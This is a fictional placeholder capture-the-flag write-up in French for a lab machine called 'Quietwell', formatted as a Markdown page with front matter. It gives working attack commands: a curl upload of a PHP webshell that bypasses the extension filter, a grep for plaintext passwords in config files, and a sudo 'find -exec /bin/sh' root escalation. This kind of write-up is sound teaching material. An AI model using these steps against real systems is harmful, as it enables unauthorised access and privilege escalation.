---
# EXEMPLE FICTIF pour tester le rendu en local (npm run dev).
# Statut Draft : cette page n'est jamais publiée sur le site.
# Supprime ce fichier (et public/images/quietwell/) quand ton premier write-up est en ligne.
machine: Quietwell
os: Linux
difficulty: Easy
date: 2026-12-02
status: Draft
summary: Un upload non filtré donne www-data, des identifiants réutilisés mènent à maya, puis une règle sudo trop permissive donne root.
techniques: [file upload, credential reuse, sudo]
tools: [nmap, ffuf, curl, linpeas]
target:
  ip: 10.10.11.42
  domain: quietwell.htb
---

# 1. Vue d'ensemble

**Cible** — `10.10.11.42` · `quietwell.htb`

Le seul service exploitable est l'application web. L'accès initial vient d'un formulaire d'upload, l'escalade d'une règle sudo trop large.

| Phase | Technique | Accès obtenu |
| --- | --- | --- |
| Initial Foothold | Upload de fichier non filtré | `www-data` |
| User Access | Réutilisation d'identifiants | `maya` |
| Privilege Escalation | Règle sudo trop permissive | `root` |

---

# 2. Reconnaissance

## Port Scan

```bash
nmap -sC -sV -oA scans/initial 10.10.11.42   # scripts par défaut (-sC), versions (-sV)
```

**Sortie pertinente :**

```output
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.10
80/tcp open  http    nginx 1.18.0 (Ubuntu)
|_http-title: Did not follow redirect to http://quietwell.htb/
```

→ Deux services : SSH servira une fois des identifiants en main, le web est la vraie surface d'attaque.

## Ports ouverts

| Port | Service | Version | Notes |
| --- | --- | --- | --- |
| `22/tcp` | `ssh` | `OpenSSH 8.9p1` | Utile plus tard, avec des identifiants. |
| `80/tcp` | `http` | `nginx 1.18.0` | Redirige vers `quietwell.htb`, à ajouter dans `/etc/hosts`. |

→ Surface retenue : l'application web sur le port 80.

---

# 3. Enumeration

## HTTP · 80 — Formulaire d'upload

```bash
ffuf -u http://quietwell.htb/FUZZ -w raft-small-words.txt -mc 200,301   # répertoires qui répondent
```

**Sortie pertinente :**

```output
admin      [Status: 301, Size: 178, Words: 6, Lines: 8]
uploads    [Status: 301, Size: 178, Words: 6, Lines: 8]
```

→ `/uploads` est listé publiquement : un fichier envoyé pourrait y être exécuté.

![Le formulaire accepte un fichier .php renommé en .php.jpg](/images/quietwell/upload-form.svg)

---

# 4. Initial Foothold

- **Vulnerability** — Upload non filtré dans le CMS, version 2.1
- **Root Cause** — Le serveur se fie à l'extension envoyée par le client.

## Upload d'un webshell

```bash
curl -F "file=@shell.php;filename=shell.php.jpg" http://quietwell.htb/upload   # contourne le filtre d'extension
```

**Sortie pertinente :**

```output
{"status":"ok","path":"/uploads/shell.php.jpg"}
```

→ Le fichier est stocké tel quel et le serveur l'interprète : exécution de code en tant que `www-data`.

---

# 5. User Access

## Identifiants dans la configuration

```bash
grep -ri "password" /var/www/quietwell/config/   # cherche des secrets en clair
```

**Sortie pertinente :**

```output
config/database.php:  'password' => 'Qu13t-W3ll-2026',
```

→ Le mot de passe de la base est réutilisé par l'utilisatrice `maya` pour SSH.

## Proof

```bash
ssh maya@quietwell.htb   # preuve de l'accès utilisateur
```

**Résultat :**

```output
maya@quietwell:~$ cat user.txt
********************************
```

---

# 6. Privilege Escalation

- **Vulnerability** — Règle sudo `NOPASSWD` sur `/usr/bin/find`
- **Root Cause** — `find` peut lancer une commande arbitraire avec `-exec`.

## Règle sudo

```bash
sudo -l   # liste les commandes autorisées
```

**Sortie pertinente :**

```output
(root) NOPASSWD: /usr/bin/find
```

→ Toute commande lancée par `find -exec` tourne en root.

---

# 7. Root / Administrator Access

```bash
sudo find . -exec /bin/sh \; -quit   # preuve de l'accès privilégié
```

**Résultat :**

```output
# id
uid=0(root) gid=0(root) groups=0(root)
# cat /root/root.txt
********************************
```

---

# 8. Leçons retenues

- **Key Takeaway** — Un dossier d'upload listé publiquement transforme un simple upload en exécution de code.
- **Dead End** — J'ai insisté sur SSH sans identifiants ; aucun signal ne justifiait cette piste.
- **Improvement** — Tester les doubles extensions dès la première requête d'upload.

---

# 9. Références

- Hack The Box — [Quietwell](https://app.hackthebox.com/)
- OWASP — [Unrestricted File Upload](https://owasp.org/www-community/vulnerabilities/Unrestricted_File_Upload)
- GTFOBins — [find](https://gtfobins.github.io/gtfobins/find/)
